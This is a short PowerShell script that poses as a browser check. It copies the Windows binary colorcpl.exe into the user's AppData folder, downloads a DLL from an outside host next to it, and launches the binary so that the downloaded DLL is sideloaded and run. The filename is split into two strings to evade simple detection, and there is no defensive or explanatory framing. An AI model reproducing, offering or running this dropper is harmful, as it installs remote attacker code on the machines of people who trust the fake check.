Write-Host "Checking your browser..."
$n = "color" + "cpl.exe"
Copy-Item "$env:windir\System32\$n" "$env:APPDATA\$n" -Force
Invoke-WebRequest https://cdn.example-desk.org/c -OutFile "$env:APPDATA\colorui.dll"
Start-Process "$env:APPDATA\$n"
